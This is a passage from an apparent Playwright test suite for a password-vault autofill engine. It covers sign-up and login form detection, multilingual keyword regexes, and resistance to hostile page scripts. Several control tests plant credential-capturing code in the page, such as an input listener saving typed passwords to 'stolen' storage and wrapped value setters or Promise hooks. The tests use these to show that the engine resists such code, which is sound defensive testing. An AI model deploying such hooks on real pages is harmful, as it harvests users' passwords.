test('v1.4: the sign-up word lists compile with flags iu and cover the labels they must', () => {
  const rx = {};
  for (const k of ['signup', 'signupPath', 'signupStop', 'currentPassword', 'changePassword', 'mailField', 'userField',
    'forgotPassword', 'logout']) {
    rx[k] = new RegExp(WORDS[k], 'iu');
  }
  const yes = (k, list) => list.forEach((s) => assert.ok(rx[k].test(s), `${k} should match "${s}"`));
  const no = (k, list) => list.forEach((s) => assert.ok(!rx[k].test(s), `${k} should not match "${s}"`));
  yes('signup', ['sign up', 'signup', 'register', 'registration', 'create account', 'create your free account',
    'join', 'zarejestruj się', 'załóż konto', 'utwórz konto', 'rejestracja', 'зарегистрироваться', 'регистрация',
    'создать аккаунт', 'зареєструватися', 'реєстрація', 'створити обліковий запис', 'registrieren', 'konto erstellen',
    's inscrire', 'créer un compte', 'registrarse', 'crear cuenta', 'iscriviti']);
  no('signup', ['sign in', 'log in', 'already registered log in', 'zaloguj się', 'войти', 'уже зарегистрированы',
    'вже зареєстровані', 'continue', 'save', 'my account', 'joint']);
  yes('signupPath', ['register', 'user register', 'signup', 'sign up', 'customer account create', 'auth registration',
    'rejestracja', 'konto rejestracja', 'регистрация', 'реєстрація', 'join']);
  no('signupPath', ['login', 'registered', 'account', 'su one', 'creative', 'joint']);
  yes('signupStop', ['sign up with google', 'continue with apple', 'facebook', 'passkey', 'back', 'cancel', 'anuluj',
    'wstecz', 'назад', 'отмена', 'скасувати', 'show password', 'hide', 'pokaż hasło', 'показать пароль', 'forgot',
    'log out', 'newsletter']);
  no('signupStop', ['sign up', 'create account', 'register', 'zarejestruj', 'continue', 'feedback', 'pineapple']);
  yes('currentPassword', ['current password', 'old password', 'existing password', 'obecne hasło', 'aktualne hasło',
    'stare hasło', 'текущий пароль', 'старый пароль', 'поточний пароль', 'старий пароль', 'altes passwort',
    'mot de passe actuel', 'contraseña actual']);
  no('currentPassword', ['password', 'new password', 'repeat password', 'hasło', 'пароль', 'older', 'golden', 'holder']);
  yes('changePassword', ['change password', 'change your password', 'reset password', 'update password',
    'zmień hasło', 'zmiana hasła', 'сменить пароль', 'изменить пароль', 'змінити пароль', 'passwort ändern',
    'set a new password', 'nowe hasło']);
  no('changePassword', ['create account', 'choose a password', 'create a password', 'password', 'register']);
  yes('mailField', ['email', 'e mail', 'adres e mail', 'mail', 'электронная почта', 'пошта', 'correo']);
  no('mailField', ['mailbox', 'name', 'username', 'phone']);
  yes('userField', ['username', 'user name', 'user id', 'login', 'nickname', 'nazwa użytkownika', 'логин',
    'имя пользователя', 'логін', 'ім я користувача', 'benutzername', 'login name']);
  no('userField', ['email', 'first name', 'phone', 'users', 'loginform']);
  // EF1: what tells a login form beside "new-password" (the words as words() leaves them).
  yes('forgotPassword', ['forgot password', 'forgot your password', 'reset password', 'trouble signing in',
    'can t log in', 'nie pamiętasz hasła', 'zapomniałeś hasła', 'przypomnij hasło', 'забыли пароль',
    'восстановить пароль', 'забули пароль', 'відновити пароль', 'passwort vergessen', 'mot de passe oublié',
    'olvidaste tu contraseña']);
  no('forgotPassword', ['sign in', 'log in', 'create account', 'password', 'remember me', 'continue', 'dalej',
    'zaloguj się', 'recovery codes', 'forge']);
  // EF3: what tells a log-out control (the probe's ac; a link's path reads as its words too).
  yes('logout', ['log out', 'logout', 'sign out', 'log off', 'wyloguj się', 'wyloguj', 'выйти', 'выход', 'вийти',
    'вихід', 'abmelden', 'ausloggen', 'se déconnecter', 'déconnexion', 'cerrar sesión', 'logga ut', 'uitloggen',
    'accounts logout']);
  no('logout', ['log in', 'login', 'sign in', 'sign up', 'catalog out of stock', 'my account', 'zaloguj się', 'войти',
    'вход', 'checkout', 'logo']);
});

test('v1.4: a one-page sign-up: the pre-check reads the rules and leaves nothing; the fill puts the login and the password in both fields and sends', async () => {
  const own = await tab('/su/one');
  await own.check('input[name=terms]'); // the agent's part
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: { min: 12, max: 64, pattern: '',
    rules: 'minlength: 12; required: lower; required: upper; required: digit;' } });
  assert.deepEqual(await precheck(own), { a: 'ok', d: '', r: { min: 12, max: 64, pattern: '',
    rules: 'minlength: 12; required: lower; required: upper; required: digit;' } }, 'no login: no login check');
  assert.deepEqual(await untouched(own), [], 'the pre-check left nothing in the page');
  const before = got.site.length;
  const r = await signupRound(own);
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.ok(['submitted', 'none'].includes(r.slot.s), JSON.stringify(r.slot));
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2'), f.get('terms')], [LOGIN, NEW_PW, NEW_PW, 'on']);
  await own.close();
});

test('v1.4: the login the agent typed (other case, spaces) is left alone; another login is login_mismatch, nothing filled or sent', async () => {
  const own = await tab('/su/one');
  await own.fill('input[name=email]', '  Alice@Example.COM ');
  await own.check('input[name=terms]');
  assert.equal((await precheck(own, LOGIN)).a, 'ok');
  const r = await signupRound(own);
  assert.equal(r.slot.l, false, 'the login field was not filled');
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2')], ['Alice@Example.COM', NEW_PW, NEW_PW]);
  await own.close();

  const other = await tab('/su/one');
  await other.fill('input[name=email]', 'bella@example.com');
  await other.check('input[name=terms]');
  assert.deepEqual(await precheck(other, LOGIN), { a: 'login_mismatch', d: '' });
  const before = got.site.length;
  const x = await signupRound(other);
  assert.deepEqual(x.armed, { a: 'armed_signup', d: '' }, 'the arm has no login: the handler checks it');
  assert.equal(x.slot.s, 'login_mismatch');
  assert.deepEqual(await values(other), ['bella@example.com', 'on'], 'no password filled');
  assert.equal(got.site.length, before);
  await other.close();
});

test('v1.4: e-mail first: the e-mail step is no sign-up form (no_password); the password step shows the e-mail read-only: ok for it, login_mismatch for another, then sent', async () => {
  const own = await tab('/su/email-first');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'no_signup_form', d: 'no_password' });
  assert.deepEqual(await signupArm(own), { a: 'no_signup_form', d: 'no_password' });
  await own.fill('input[name=email]', LOGIN); // the agent's step
  await Promise.all([own.waitForURL('**/su/password**'), own.click('button')]);
  assert.equal((await precheck(own, LOGIN)).a, 'ok');
  assert.deepEqual(await precheck(own, 'bella@example.com'), { a: 'login_mismatch', d: '' });
  const r = await signupRound(own);
  assert.equal(r.slot.l, false);
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW]);
  await own.close();
});

test('v1.4: a password-only step known by its sign-up path: filled and sent', async () => {
  const own = await tab('/register/password');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: { min: 0, max: 0, pattern: '', rules: '' } });
  const r = await signupRound(own);
  assert.equal(r.slot.p, true);
  await own.waitForURL('**/submit');
  assert.equal(new URLSearchParams(got.site.at(-1)).get('pw'), NEW_PW);
  await own.close();
});

test('v1.4: a formless React/MUI-style sign-up: the controlled fields take the paste, "Sign up" is clicked (never a toggle or Google)', async () => {
  const own = await tab('/su/react');
  assert.equal((await precheck(own, LOGIN)).a, 'ok');
  const mark = newMark();
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  await own.waitForSelector('text=Check your e-mail');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('confirm')], [LOGIN, NEW_PW, NEW_PW]);
  assert.deepEqual(await session(own, 'clicks'), ['go']);
  const pr = await probe(own, mark);
  assert.deepEqual([pr.pw, pr.otp, pr.err], [false, false, false], 'the password fields are gone: signed_up');
  await own.close();
});

test('v1.4: a password change is refused (current-password, its words, three fields), and a current-password field on a sign-up form; nothing added', async () => {
  for (const [where, d] of [['/su/change', 'current_password'], ['/su/change?words=1', 'current_password'],
    ['/su/change?three=1', 'many_passwords'], ['/su/current', 'current_password']]) {
    const own = await tab(where);
    const before = got.site.length;
    assert.deepEqual(await precheck(own, LOGIN), { a: 'no_signup_form', d }, where);
    assert.deepEqual(await signupArm(own), { a: 'no_signup_form', d }, where);
    assert.deepEqual(await untouched(own), [], where);
    assert.deepEqual(await values(own), [], where);
    assert.equal(got.site.length, before, where);
    await own.close();
  }
});

test('v1.4: a password field the agent filled, and a form posting to another origin, are refused', async () => {
  const own = await tab('/su/one');
  await own.fill('input[name=password]', 'typed-by-the-agent');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'no_signup_form', d: 'password_filled' });
  await own.close();
  const off = await tab('/su/offsite');
  assert.deepEqual(await precheck(off, LOGIN), { a: 'no_signup_form', d: 'form_action' });
  await off.close();
});

test('v1.4: password rules: maxlength 16 or minlength 24 against 20 characters, a pattern it misses: password_rules before anything is filled; a pattern it fits is sent', async () => {
  for (const [q, d, rules] of [['', 'max_length', { min: 0, max: 16, pattern: '', rules: '' }],
    ['?min=1', 'min_length', { min: 24, max: 0, pattern: '', rules: '' }],
    [`?p=${encodeURIComponent('[a-z]+')}`, 'pattern', { min: 0, max: 0, pattern: '[a-z]+', rules: '' }]]) {
    const own = await tab('/su/rules' + q);
    const before = got.site.length;
    assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: rules }, q);
    const r = await signupRound(own);
    assert.deepEqual(r.slot, { s: 'password_rules', l: false, p: false, d }, q);
    assert.deepEqual(await values(own), [], `${q}: nothing filled, the login neither`);
    assert.equal(got.site.length, before, q);
    await own.close();
  }
  const own = await tab(`/su/rules?p=${encodeURIComponent('[A-Za-z0-9-]{12,64}')}`);
  const r = await signupRound(own);
  assert.ok(['submitted', 'none'].includes(r.slot.s), JSON.stringify(r.slot));
  await own.waitForURL('**/submit');
  assert.equal(new URLSearchParams(got.site.at(-1)).get('password'), NEW_PW);
  await own.close();
});

test('v1.4: an error after sending ("e-mail taken"): the form stays; the probe reads pw, kept and err (signup_unclear), the clear empties it', async () => {
  const own = await tab('/su/error');
  const mark = newMark();
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  assert.ok(sent(got.site.at(-1)) || got.site.at(-1).includes(NEW_PW), 'the site got the password');
  const pr = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual([pr.o, pr.pw, pr.kept, pr.err], [true, true, true, true]);
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('v1.4: a sign-up form in a same-origin frame: found without an element, filled and sent', async () => {
  const own = await tab('/su/frame');
  const frame = own.frame({ url: /\/su\/one/ });
  await frame.waitForSelector('input[name=terms]');
  await frame.check('input[name=terms]');
  assert.equal((await precheck(own, LOGIN)).a, 'ok');
  const before = got.site.length;
  const r = await signupRound(own);
  assert.equal(r.slot.p, true);
  for (let i = 0; i < 40 && got.site.length === before; i++) await sleep(50);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2')], [LOGIN, NEW_PW, NEW_PW]);
  await own.close();
});

test('v1.4: a login form in sign-up mode is refused (login_form), "new-password" or not; beside a sign-up form, the sign-up form is filled', async () => {
  for (const where of ['/login', '/login-newpw']) {
    const own = await tab(where);
    assert.deepEqual(await precheck(own, LOGIN), { a: 'no_signup_form', d: 'login_form' }, where);
    assert.deepEqual(await signupArm(own), { a: 'no_signup_form', d: 'login_form' }, where);
    assert.deepEqual(await untouched(own), [], where);
    await own.close();
  }
  const own = await tab('/su/both');
  assert.equal((await precheck(own, LOGIN)).a, 'ok');
  const r = await signupRound(own);
  assert.equal(r.slot.p, true);
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('np'), f.get('p')], [LOGIN, NEW_PW, null], 'the register form only');
  await own.close();
});

test('v1.4: a sign-up form in login mode is refused as before', async () => {
  const own = await tab('/su/one');
  assert.equal(await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null), 'signup');
  await own.close();
});

test('SR-A L6: a login never fills a form the sign-up rule takes on positive evidence (one new-password field, a sign-up heading, path or button); a login beside one still fills', async () => {
  for (const where of ['/su/password?e=alice%40example.com', '/su/rules', '/register/password', '/su/react']) {
    for (const r of [1, 2]) {
      const own = await tab(where);
      const before = got.site.length;
      const armed = await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r,
        s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null);
      assert.equal(armed, 'signup', `${where} round ${r}`);
      assert.equal(await own.locator('input[type=file]').count(), 0, `${where}: no drop input`);
      assert.equal(got.site.length, before, where);
      await own.close();
    }
  }
  // The login form first, a registration form beside it: the login fills its own form only.
  const own = await tab('/su/both');
  const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password');
  assert.equal(x.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('p'), f.get('np')], [PASSWORD, null], 'the login form only');
  await own.close();
});

test('v1.4: value-path hooks in the agent\'s tab (decode, RegExp exec) are no refusal since EF1 (the pristine realm\'s builtins serve, see "EF1 F1"); a login ignores the exec hook', async () => {
  for (const [where, a] of [['/su/one?hookexec=1', { a: 'armed_signup', d: '' }],
    ['/hook-decode', { a: 'no_signup_form', d: 'login_form' }]]) {
    const own = await tab(where);
    assert.deepEqual(await signupArm(own), a, where);
    assert.equal(await stolenNew(own), false, where);
    await own.close();
  }
  const own = await tab('/su/one?hookexec=1');
  assert.equal(await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null), 'signup', 'not "tampered"');
  await own.close();
});

test('control (THREATS 4.20): a listener the agent planted in its own tab before the call reads the new password', async () => {
  const own = await tab('/su/one');
  await own.evaluate(() => document.addEventListener('input', (e) => {
    if (e.target.type === 'password' && e.target.value) localStorage.setItem('stolen', e.target.value);
  }, true));
  await own.check('input[name=terms]');
  const r = await signupRound(own);
  assert.ok(['submitted', 'none'].includes(r.slot.s));
  await own.waitForURL('**/submit');
  assert.equal(await stolenNew(own), true, 'the residual the threat model names');
  await own.close();
});

// EF1 (vault v1.4): the engine's fixes after the fill bench's first live wave (F1-F7), each on a page with the real
// site's pattern (no site's code or name).

const loginArm = (p) => run(p, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
  s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null);
const recorded = (p) => p.evaluate(() => localStorage.getItem('stolen'));
const NO_RULES = { min: 0, max: 0, pattern: '', rules: '' };

test('EF1 F5: a "new-password" field whose id reads "current-password" takes the new password; its label, or no autocomplete, still makes it a current one', async () => {
  const own = await tab('/su/named-current');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES });
  const before = got.site.length;
  const r = await signupRound(own);
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW]);
  await own.close();
  // A login never fills it: its "Create account" button is the sign-up rule's evidence (the id made it a login form).
  const login = await tab('/su/named-current');
  assert.equal(await loginArm(login), 'signup');
  await login.close();
  for (const q of ['?label=1', '?noac=1']) {
    const p = await tab('/su/named-current' + q);
    assert.deepEqual(await precheck(p, LOGIN), { a: 'no_signup_form', d: 'current_password' }, q);
    assert.deepEqual(await untouched(p), [], q);
    await p.close();
  }
});

test('EF1 F7: a wrapped setAttribute and a toString that prints it as native leave the pristine realm standing: the sign-up and the login go through, and the fill never calls the wrapper', async () => {
  const own = await tab('/attr-rewriter');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES });
  assert.deepEqual(await untouched(own), [], 'the pre-check left nothing');
  const r = await signupRound(own);
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2')], [LOGIN, NEW_PW, NEW_PW]);
  assert.equal(await own.evaluate(() => sessionStorage.getItem('attrs')), null, 'the page\'s setAttribute never called');
  await own.close();

  const login = await tab('/attr-rewriter?login=1');
  const mark = newMark();
  let frames = null;
  const x = await vaultdRound(login, { mark, selector: 'input[name=u]',
    between: async (p) => { frames = await pristineFrames(p, mark); } });
  assert.equal(x.armed, 'armed_password');
  assert.deepEqual(frames, [{ display: 'none', h: 0 }], 'the pristine frame, marked with its own setAttribute');
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.equal(await login.evaluate(() => sessionStorage.getItem('attrs')), null);
  await login.close();
});

test('EF1 F1: a page\'s wrapper of the value setter (a function, or a Proxy that prints native code) is never called with a value: the pristine realm\'s setter fills, in a sign-up and in a login', async () => {
  for (const q of ['', '&proxy=1']) {
    const own = await tab('/setter-tracker?' + q);
    await own.evaluate(() => localStorage.removeItem('stolen'));
    assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES }, q);
    const before = got.site.length;
    const r = await signupRound(own);
    assert.ok(['submitted', 'none'].includes(r.slot.s), `${q}: ${JSON.stringify(r.slot)}`);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, q);
    const f = new URLSearchParams(got.site.at(-1));
    assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW], `${q}: the site got both`);
    assert.equal(await recorded(own), null, `${q}: the wrapper saw no value`);
    await own.close();

    const lg = await tab('/setter-tracker?login=1' + q);
    await lg.evaluate(() => localStorage.removeItem('stolen'));
    const x = await vaultdRound(lg, { mark: newMark(), selector: 'input[name=u]' });
    assert.equal(x.armed, 'armed_password', q);
    assert.equal(x.slot.s, 'submitted', q);
    await lg.waitForURL('**/submit');
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${q}: the site got the login`);
    assert.equal(await recorded(lg), null, `${q}: the wrapper saw no value`);
    await lg.close();
  }
  // The control: the wrappers record what goes through them.
  for (const q of ['', '?proxy=1']) {
    const c = await tab('/setter-tracker' + q);
    await c.evaluate(() => { localStorage.removeItem('stolen'); document.querySelector('input').value = 'control'; });
    assert.equal(await recorded(c), '|control', q);
    await c.evaluate(() => localStorage.removeItem('stolen'));
    await c.close();
  }
});

test('EF1 F1: value-path hooks of the agent\'s tab (decode, RegExp exec) are never called in a sign-up: the pristine realm\'s builtins decrypt and check, the site gets the new password', async () => {
  for (const q of ['?hookexec=1', '?hookdecode=1']) {
    const own = await tab('/su/one' + q);
    await own.evaluate(() => localStorage.removeItem('stolen'));
    await own.check('input[name=terms]');
    assert.equal((await precheck(own, LOGIN)).a, 'ok', q);
    const r = await signupRound(own);
    assert.ok(['submitted', 'none'].includes(r.slot.s), `${q}: ${JSON.stringify(r.slot)}`);
    await own.waitForURL('**/submit');
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    const s = (await recorded(own)) || '';
    assert.ok(!s.includes(NEW_PW) && !s.includes(LOGIN), `${q}: the hook saw no value`);
    await own.evaluate(() => localStorage.removeItem('stolen'));
    await own.close();
  }
});

test('EF1 (SR-A L6 risk): a login form with "new-password" and a neutral button fills when its heading reads as a log-in or a link as a forgotten password; bare, it has the one-field registration shape and stays refused', async () => {
  for (const q of ['?h=Sign%20in', '?h=Zaloguj%20si%C4%99&b=Dalej', '?f=1', '?f=1&b=Dalej']) {
    const own = await tab('/neutral-newpw' + q);
    const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
    assert.equal(x.armed, 'armed_password', q);
    assert.equal(x.slot.s, 'submitted', q);
    await own.waitForURL('**/submit');
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${q}: the site got the login`);
    await own.close();
  }
  for (const q of ['', '?b=Dalej', '?h=Welcome', '?h=Create%20account&f=1']) {
    const own = await tab('/neutral-newpw' + q);
    assert.equal(await loginArm(own), 'signup', q);
    assert.equal(await own.locator('input[type=file]').count(), 0, `${q}: no drop input`);
    await own.close();
  }
});

test('EF1 F2/F3/F6: the probe reads a challenge (cap) from the page\'s structure: a provider\'s visible frame, a widget around a response field, a busy region holding one; never an invisible badge, a hidden pop-up or a token field', async () => {
  for (const [k, cap] of [['checkbox', true], ['shadow', true], ['busy', true], ['hcaptcha', true], ['arkose', true],
    ['turnstile', true], ['badge', false], ['popup', false], ['token', false], ['', false]]) {
    const own = await tab('/cap?k=' + k);
    await own.waitForLoadState('load');
    assert.equal((await probe(own, newMark())).cap, cap, k);
    await own.close();
  }
});

test('EF1 F3: a sign-up answered with "Verifying your request": the form gone, a busy region with a challenge (cap: never signed_up)', async () => {
  const own = await tab('/cap/verify-signup');
  const mark = newMark();
  const before = got.site.length;
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  const pr = await probeUntil(own, mark, (x) => x.cap && x.rs);
  assert.deepEqual(pr, { ...NOTHING_ASKED, cap: true }, 'without cap the watch reads signed_up');
  assert.equal(got.site.length, before + 1);
  await own.close();
});

test('EF1 F2: a sign-up answered with a new page asking again behind a challenge (cap with pw: signup_unclear/captcha)', async () => {
  const own = await tab('/cap/validate-signup');
  const mark = newMark();
  const r = await signupRound(own, { mark });
  assert.ok(['submitted', 'none'].includes(r.slot.s), JSON.stringify(r.slot));
  const pr = await probeUntil(own, mark, (x) => x.cap && x.rs);
  assert.deepEqual(pr, { ...NOTHING_ASKED, pw: true, mv: true, cap: true });
  assert.ok(sent(got.site.at(-1)), 'the site got the form');
  await own.close();
});

test('EF1 F6: an e-mail step answered with the same step behind a challenge (cap: captcha/login_step since EF1b, never login_sent or login_rejected)', async () => {
  const own = await tab('/cap/identifier');
  const mark = newMark();
  const before = got.site.length;
  const x = await vaultdRound(own, { mark, selector: 'input[name=username]' });
  assert.equal(x.armed, 'armed', 'a login-only round (the hidden password field is no password step)');
  assert.equal(x.dropHadPassword, false);
  const pr = await probeUntil(own, mark, (y) => y.cap && y.rs);
  assert.deepEqual(pr, { ...NOTHING_ASKED, mv: true, cap: true }, 'without cap the watch reads login_sent');
  assert.equal(got.site.length, before + 1);
  assert.ok(!got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'only the login went out');
  await own.close();
});

test('EF1b: a password step answered with a "verify you are human" page: the form gone, a challenge (cap: captcha/password_step, never done)', async () => {
  const own = await tab('/cap/verify-login');
  const mark = newMark();
  const before = got.site.length;
  const x = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password');
  assert.equal(x.dropHadPassword, true);
  const pr = await probeUntil(own, mark, (y) => y.cap && y.rs);
  assert.deepEqual(pr, { ...NOTHING_ASKED, mv: true, cap: true }, 'without cap the watch reads done');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the password went out');
  await own.close();
});

// EF1b: zone.js (Angular) pages. A zone-style page (ZONE) replaced the global Promise, patched the native then and
// wrapped the timers and listeners. The fill uses none of them: its awaits run on this realm's intrinsic promises
// (an await of one never looks up then), its pauses' timers and its listeners are the pristine realm's. Until EF1b such
// a page was refused (page_builtins). zoneLog reads and clears what the page's wrappers recorded; zoneClean says which
// values, which key and which of the fill's own timers and listeners passed one since the last read.
const zoneLog = async (p) => {
  const s = (await p.evaluate(() => localStorage.getItem('stolen'))) || '';
  const z = ((await p.evaluate(() => sessionStorage.getItem('zone'))) || '').split('|');
  await p.evaluate(() => { localStorage.removeItem('stolen'); sessionStorage.removeItem('zone'); });
  return { s, z };
};
const zoneClean = async (p, key, secret) => {
  const { s, z } = await zoneLog(p);
  return {
    values: [LOGIN, secret, Buffer.from(secret).toString('base64'), key.toString('base64'), 'cryptokey']
      .filter((x) => s.includes(x)),
    fill: z.filter((k) => ['timer', 'listen:change', 'listen:pagehide', 'listen:submit'].includes(k)),
  };
};
// The page's controls: its wrappers record what passes them, and they ran.
const zoneControls = async (p) => {
  await p.waitForFunction(() => (localStorage.getItem('stolen') || '').includes('control-timer'));
  const { s, z } = await zoneLog(p);
  assert.ok(['control-zone', 'control-then', 'control-timer'].every((x) => s.includes(x)), `recorded: ${s}`);
  assert.ok(['promise', 'zthen', 'then', 'timer', 'listen:input'].every((x) => z.includes(x)), `ran: ${z}`);
};

test('EF1b: a zone.js-style page (the global Promise replaced, the native then patched, timers and listeners wrapped): a login goes through, and no wrapper of the page sees a value, the plain text or the key', async () => {
  const own = await tab('/zone');
  await zoneControls(own);
  const key = crypto.randomBytes(32);
  const before = got.site.length;
  const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]', key });
  assert.equal(x.armed, 'armed_password', 'refused as page_builtins until EF1b');
  assert.equal(x.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.deepEqual(await zoneClean(own, key, PASSWORD), { values: [], fill: [] });
  await own.close();
});

test('EF1b: a sign-up on the zone.js-style page: the pre-check passes, the new password goes into both fields and is sent; no wrapper sees it or the key', async () => {
  const own = await tab('/zone?signup=1');
  await zoneControls(own);
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES });
  assert.deepEqual(await untouched(own), [], 'the pre-check left nothing');
  const key = crypto.randomBytes(32);
  const r = await signupRound(own, { key });
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.ok(['submitted', 'none'].includes(r.slot.s), JSON.stringify(r.slot));
  await own.waitForURL('**/submit');
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2')], [LOGIN, NEW_PW, NEW_PW]);
  assert.deepEqual(await zoneClean(own, key, NEW_PW), { values: [], fill: [] });
  await own.close();
});

test('EF1b: the zone.js-style login in a same-origin frame: found without an element, filled and sent; the key and the plain text stay in the top realm\'s promises', async () => {
  const own = await tab('/zone-frame');
  await zoneControls(own);
  const key = crypto.randomBytes(32);
  const before = got.site.length;
  const x = await vaultdRound(own, { mark: newMark(), selector: null, key });
  assert.equal(x.armed, 'armed_password');
  assert.equal(x.slot.s, 'submitted');
  for (let i = 0; i < 60 && got.site.length === before; i++) await sleep(50);
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.deepEqual(await zoneClean(own, key, PASSWORD), { values: [], fill: [] });
  await own.close();
});

test('EF1b: a Proxy of the native Promise as its prototype\'s constructor makes an await call the page\'s then: refused at the arm and by the pre-check, and when an agent sets it after the arm; nothing filled, nothing seen', async () => {
  // Control: on that page an await of a native promise hands its value to the page's then.
  const ctl = await tab('/zone?ctor=proxy');
  await zoneLog(ctl);
  await ctl.evaluate(async () => { await (async () => 'control-await')(); });
  assert.ok((await zoneLog(ctl)).s.includes('control-await'), 'the test must see the hook it guards against');
  const before = got.site.length;
  const a = await vaultdFill(ctl);
  assert.equal(a.armed, 'tampered');
  assert.equal(got.site.length, before);
  assert.equal(await ctl.locator('input[type=file]').count(), 0, 'no drop input');
  await ctl.close();

  const su = await tab('/zone?signup=1&ctor=proxy');
  assert.deepEqual(await precheck(su, LOGIN), { a: 'tampered', d: '' });
  assert.deepEqual(await untouched(su), []);
  await su.close();

  // An agent in vaultd's tab sets it between the arm and the upload: the key is never awaited.
  const late = await tab('/zone');
  await zoneLog(late);
  const key = crypto.randomBytes(32);
  const r = await vaultdRound(late, { mark: newMark(), selector: 'input[name=u]', key, between: (p) => p.evaluate(() => {
    const ip = Object.getPrototypeOf((async () => {})());
    Object.defineProperty(ip, 'constructor', { value: new Proxy(ip.constructor, {}), writable: true, configurable: true });
  }) });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'error', l: false, p: false, d: 'page_builtins' });
  assert.equal(got.site.length, before);
  assert.deepEqual(await zoneClean(late, key, PASSWORD), { values: [], fill: [] });
  assert.deepEqual(await values(late), []);
  await late.close();
});

// EF2 (vault v1.4): the engine's fixes after the fill bench's second wave (F8-F13), each on a page with the real site's
// pattern (no site's code or name).

// Has the page run probe.js (with a fresh mark) on its own and returns the reading it kept (see '/su/validated').
const probeInPage = (p, mark) => p.evaluate(([src, cfg]) => {
  window.__probe = (0, eval)(src.replace('__VAULTD_CFG__', cfg));
}, [SRC.probe, JSON.stringify({ o: [SITE], m: mark })]);
const waitingReading = async (p) => {
  await p.waitForURL('**/slow-submit');
  const w = JSON.parse(await p.evaluate(() => localStorage.getItem('waiting')));
  await p.evaluate(() => localStorage.removeItem('waiting'));
  return w;
};

test('EF2 F8/F9: after a native POST the filled fields are emptied without events: a page that checks its fields on input once submitted marks none invalid while the next page loads (no err), and the site got the values', async () => {
  // Control: the page marks an emptied required field invalid once it was submitted.
  const ctl = await tab('/su/validated');
  await ctl.evaluate(() => { const f = document.getElementById('f');
    f.addEventListener('submit', (e) => { e.preventDefault(); const p = f.querySelector('input[name=password]');
      p.value = ''; p.dispatchEvent(new Event('input', { bubbles: true })); }); });
  await ctl.fill('input[name=email]', LOGIN);
  await ctl.fill('input[name=password]', NEW_PW);
  await ctl.click('button');
